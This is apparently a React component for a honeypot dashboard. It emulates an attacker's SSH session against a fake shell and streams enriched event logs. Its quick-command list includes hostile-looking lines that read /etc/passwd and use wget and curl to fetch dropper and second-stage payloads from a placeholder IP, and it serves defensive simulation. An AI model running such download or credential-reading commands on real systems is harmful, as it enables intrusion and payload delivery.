import { useEffect, useRef, useState } from 'react';
import { Terminal, Play, RotateCcw } from 'lucide-react';
import type { HoneypotEvent } from '../types';
import { enrichIpMetadata } from '../mlEngine';
import { executeVirtualCommand } from '../virtualShell';

interface SshTerminalViewProps {
  recentEvents: HoneypotEvent[];
  onCaptureEvent: (event: HoneypotEvent) => void;
}

interface TerminalLine {
  id: string;
  kind: 'banner' | 'input' | 'output' | 'system';
  text: string;
}

const PRESET_SOURCES = [
  { label: 'Tor Exit (Frankfurt)', ip: '185.220.101.99' },
  { label: 'Selectel RU (Moscow)', ip: '45.155.205.44' },
  { label: 'Censys Scanner (US)', ip: '167.94.138.77' },
  { label: 'Tencent Cloud (CN)', ip: '118.25.64.91' },
];

const QUICK_COMMANDS = [
  'whoami',
  'id',
  'uname -a',
  'ls -la',
  'cat /etc/passwd',
  'wget http://198.51.100.77/dropper.sh',
  'curl -s http://198.51.100.77/stage2.bin',
  'exit',
];

export function SshTerminalView({
  recentEvents,
  onCaptureEvent,
}: SshTerminalViewProps) {
  const [srcIp, setSrcIp] = useState('185.220.101.99');
  const [username, setUsername] = useState('root');
  const [password, setPassword] = useState('S3rv3r!Adm1n#2026');
  const [connected, setConnected] = useState(false);
  const [sessionId, setSessionId] = useState('');
  const [cwd, setCwd] = useState('/root');
  const [commandInput, setCommandInput] = useState('');
  const [lines, setLines] = useState<TerminalLine[]>([
    {
      id: 'init-1',
      kind: 'system',
      text: 'SentinelPot SSH Listener active on 0.0.0.0:2222 · Banner: SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.1',
    },
    {
      id: 'init-2',
      kind: 'system',
      text: 'Configure simulated attacker IP and credentials above, then click Connect SSH Session.',
    },
  ]);

  const scrollRef = useRef<HTMLDivElement>(null);

  useEffect(() => {
    if (scrollRef.current) {
      scrollRef.current.scrollTop = scrollRef.current.scrollHeight;
    }
  }, [lines]);

  const buildEvent = (
    sid: string,
    event_type: HoneypotEvent['event_type'],
    extra: Partial<HoneypotEvent> = {}
  ): HoneypotEvent => {
    const meta = enrichIpMetadata(srcIp);
    return {
      id: `live_${Date.now()}_${Math.random().toString(16).slice(2, 7)}`,
      timestamp: new Date().toISOString(),
      session_id: sid,
      event_type,
      src_ip: srcIp,
      src_port: 49214,
      country: meta.country,
      country_iso: meta.country_iso,
      city: meta.city,
      latitude: meta.latitude,
      longitude: meta.longitude,
      asn: meta.asn,
      asn_org: meta.asn_org,
      abuse_score: meta.abuse_score,
      enrichment_source: 'live_simulator',
      ...extra,
    };
  };

  const handleConnect = () => {
    const sid = `live_${Math.random().toString(16).slice(2, 10)}`;
    const initialCwd = username === 'root' ? '/root' : '/home/ubuntu';
    setSessionId(sid);
    setCwd(initialCwd);
    setConnected(true);

    onCaptureEvent(buildEvent(sid, 'connection_open'));
    onCaptureEvent(
      buildEvent(sid, 'auth_attempt', {
        username,
        password,
        success: true,
      })
    );

    setLines([
      {
        id: `${sid}-1`,
        kind: 'banner',
        text: `$ ssh -p 2222 ${username}@sentinelpot  # emulated from ${srcIp}`,
      },
      {
        id: `${sid}-2`,
        kind: 'system',
        text: 'Remote banner: SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.1',
      },
      {
        id: `${sid}-3`,
        kind: 'output',
        text: [
          'Welcome to Ubuntu 22.04.3 LTS (GNU/Linux 5.15.0-91-generic x86_64)',
          '',
          ' * Documentation:  https://help.ubuntu.com',
          ' * Management:     https://landscape.canonical.com',
          '',
          'Last login: Tue Jan 14 07:19:03 2026 from 10.0.14.8',
        ].join('\n'),
      },
    ]);
  };

  const handleDisconnect = () => {
    if (!connected) return;
    onCaptureEvent(buildEvent(sessionId, 'connection_close'));
    setConnected(false);
    setLines((prev) => [
      ...prev,
      { id: `close-${Date.now()}`, kind: 'system', text: 'Connection closed by remote host.' },
    ]);
  };

  const runCommand = (raw: string) => {
    if (!connected) return;
    const cmd = raw.trim();
    const promptSymbol = username === 'root' ? '#' : '$';
    const displayDir = cwd === '/root' || cwd === `/home/${username}` ? '~' : cwd;
    const prompt = `${username}@prod-web-01:${displayDir}${promptSymbol} `;

    if (!cmd) {
      setLines((prev) => [...prev, { id: `empty-${Date.now()}`, kind: 'input', text: prompt }]);
      return;
    }

    onCaptureEvent(
      buildEvent(sessionId, 'shell_command', {
        username,
        command: cmd,
      })
    );

    const res = executeVirtualCommand(cmd, username, cwd);
    if (res.clear) {
      setLines([]);
      setCwd(res.cwd);
      return;
    }

    const nextLines: TerminalLine[] = [
      { id: `in-${Date.now()}-${Math.random()}`, kind: 'input', text: `${prompt}${cmd}` },
    ];
    if (res.output) {
      nextLines.push({
        id: `out-${Date.now()}-${Math.random()}`,
        kind: 'output',
        text: res.output,
      });
    }
    setLines((prev) => [...prev, ...nextLines]);
    setCwd(res.cwd);

    if (res.shouldExit) {
      onCaptureEvent(buildEvent(sessionId, 'connection_close'));
      setConnected(false);
    }
  };

  const promptSymbol = username === 'root' ? '#' : '$';
  const displayDir = cwd === '/root' || cwd === `/home/${username}` ? '~' : cwd;

  return (
    <div className="space-y-6">
      {/* Connection Bar */}
      <div className="bg-[#111827] border border-slate-800 rounded-lg p-5">
        <div className="flex flex-wrap items-end gap-4">
          <div className="flex-1 min-w-[180px]">
            <label className="block text-xs text-slate-400 mb-1.5">
              Simulated Attacker IP
            </label>
            <input
              type="text"
              value={srcIp}
              onChange={(e) => setSrcIp(e.target.value)}
              disabled={connected}
              className="w-full bg-[#0B111C] border border-slate-700 rounded-md px-3 py-2 text-xs font-mono text-slate-100 focus:outline-none focus:border-sky-500 disabled:opacity-60"
            />
          </div>

          <div className="w-40">
            <label className="block text-xs text-slate-400 mb-1.5">Username</label>
            <input
              type="text"
              value={username}
              onChange={(e) => setUsername(e.target.value)}
              disabled={connected}
              className="w-full bg-[#0B111C] border border-slate-700 rounded-md px-3 py-2 text-xs font-mono text-slate-100 focus:outline-none focus:border-sky-500 disabled:opacity-60"
            />
          </div>

          <div className="flex-1 min-w-[180px]">
            <label className="block text-xs text-slate-400 mb-1.5">
              Captured Password
            </label>
            <input
              type="text"
              value={password}
              onChange={(e) => setPassword(e.target.value)}
              disabled={connected}
              className="w-full bg-[#0B111C] border border-slate-700 rounded-md px-3 py-2 text-xs font-mono text-slate-100 focus:outline-none focus:border-sky-500 disabled:opacity-60"
            />
          </div>

          {!connected ? (
            <button
              type="button"
              onClick={handleConnect}
              className="inline-flex items-center gap-2 px-4 py-2 text-xs font-medium bg-sky-500 text-slate-950 rounded-md hover:bg-sky-400 transition-colors whitespace-nowrap shrink-0 cursor-pointer"
            >
              <Play className="w-3.5 h-3.5" />
              Connect SSH Session
            </button>
          ) : (
            <button
              type="button"
              onClick={handleDisconnect}
              className="inline-flex items-center gap-2 px-4 py-2 text-xs font-medium bg-slate-800 text-slate-100 border border-slate-700 rounded-md hover:bg-slate-700 transition-colors whitespace-nowrap shrink-0 cursor-pointer"
            >
              <RotateCcw className="w-3.5 h-3.5" />
              Close Session
            </button>
          )}
        </div>

        <div className="mt-4 pt-3 border-t border-slate-800/80 flex flex-wrap items-center gap-3 text-xs">
          <span className="text-slate-400">Source IP presets:</span>
          {PRESET_SOURCES.map((preset) => (
            <button
              key={preset.ip}
              type="button"
              disabled={connected}
              onClick={() => setSrcIp(preset.ip)}
              className={`px-2.5 py-1 rounded text-xs transition-colors whitespace-nowrap shrink-0 cursor-pointer disabled:opacity-50 ${
                srcIp === preset.ip
                  ? 'bg-slate-800 text-sky-300 border border-slate-700'
                  : 'text-slate-400 hover:text-slate-200 hover:bg-slate-800/50'
              }`}
            >
              {preset.label}
            </button>
          ))}
        </div>
      </div>

      {/* Interactive Terminal + Live JSONL Stream */}
      <div className="grid grid-cols-1 lg:grid-cols-12 gap-6">
        <div className="lg:col-span-7 bg-[#111827] border border-slate-800 rounded-lg flex flex-col overflow-hidden">
          <div className="px-4 py-3 border-b border-slate-800 flex items-center justify-between gap-4">
            <div className="flex items-center gap-2 text-xs font-medium text-slate-200">
              <Terminal className="w-4 h-4 text-sky-400" />
              <span>Emulated PTY Shell (Zero Host Execution)</span>
            </div>
            <span className="text-xs font-mono text-slate-400">
              {connected ? `Session ${sessionId}` : 'Disconnected'}
            </span>
          </div>

          <div
            ref={scrollRef}
            className="h-[360px] overflow-y-auto p-4 bg-[#080D16] font-mono text-xs leading-relaxed space-y-1.5"
          >
            {lines.map((line) => (
              <pre
                key={line.id}
                className={`whitespace-pre-wrap break-words font-mono ${
                  line.kind === 'banner'
                    ? 'text-sky-300'
                    : line.kind === 'system'
                    ? 'text-slate-500'
                    : line.kind === 'input'
                    ? 'text-emerald-300'
                    : 'text-slate-200'
                }`}
              >
                {line.text}
              </pre>
            ))}
          </div>

          <form
            onSubmit={(e) => {
              e.preventDefault();
              runCommand(commandInput);
              setCommandInput('');
            }}
            className="px-4 py-3 bg-[#0B111C] border-t border-slate-800 flex items-center gap-2"
          >
            <span className="font-mono text-xs text-emerald-400 shrink-0">
              {connected ? `${username}@prod-web-01:${displayDir}${promptSymbol}` : 'offline>'}
            </span>
            <input
              type="text"
              value={commandInput}
              onChange={(e) => setCommandInput(e.target.value)}
              disabled={!connected}
              placeholder={
                connected
                  ? 'Type command (ls, uname -a, cat /etc/passwd, wget ...)'
                  : 'Connect an SSH session above to start typing'
              }
              className="flex-1 bg-transparent font-mono text-xs text-slate-100 focus:outline-none placeholder:text-slate-600 disabled:cursor-not-allowed"
            />
          </form>

          <div className="px-4 py-2.5 bg-[#111827] border-t border-slate-800 flex flex-wrap items-center gap-1.5">
            <span className="text-xs text-slate-400 mr-1">Quick probe:</span>
            {QUICK_COMMANDS.map((cmd) => (
              <button
                key={cmd}
                type="button"
                disabled={!connected}
                onClick={() => runCommand(cmd)}
                className="px-2 py-1 text-[11px] font-mono bg-[#0B111C] border border-slate-800 rounded text-slate-300 hover:border-sky-500/60 hover:text-sky-300 transition-colors disabled:opacity-40 cursor-pointer whitespace-nowrap"
              >
                {cmd}
              </button>
            ))}
          </div>
        </div>

        {/* Live JSONL Event Tail */}
        <div className="lg:col-span-5 bg-[#111827] border border-slate-800 rounded-lg flex flex-col overflow-hidden">
          <div className="px-4 py-3 border-b border-slate-800 flex items-center justify-between gap-2">
            <span className="text-xs font-medium text-slate-200">
              Live Enriched JSONL Tail
            </span>
            <span className="text-xs font-mono tabular-nums text-slate-400">
              logs/enriched_events.jsonl
            </span>
          </div>

          <div className="h-[448px] overflow-y-auto p-3 bg-[#080D16] font-mono text-[11px] space-y-2">
            {recentEvents.slice(-14).reverse().map((ev) => (
              <div
                key={ev.id}
                className="p-2.5 bg-[#0F172A]/80 border border-slate-800/90 rounded text-slate-300 leading-relaxed break-all"
              >
                <div className="flex items-center justify-between gap-2 text-[10px] text-slate-400 mb-1">
                  <span className="text-sky-400">{ev.event_type}</span>
                  <span className="tabular-nums">{ev.timestamp.slice(11, 19)} UTC</span>
                </div>
                <div>
                  <span className="text-slate-500">src=</span>
                  <span className="text-slate-100">{ev.src_ip}</span>
                  <span className="text-slate-500"> · geo=</span>
                  <span>
                    {ev.city}, {ev.country_iso}
                  </span>
                  <span className="text-slate-500"> · abuse=</span>
                  <span
                    className={ev.abuse_score >= 80 ? 'text-red-400' : 'text-slate-200'}
                  >
                    {ev.abuse_score}
                  </span>
                </div>
                {ev.username && ev.event_type === 'auth_attempt' && (
                  <div className="text-amber-300 mt-0.5">
                    auth: {ev.username} / {ev.password}
                  </div>
                )}
                {ev.command && (
                  <div className="text-emerald-300 mt-0.5">cmd: {ev.command}</div>
                )}
              </div>
            ))}
          </div>
        </div>
      </div>
    </div>
  );
}
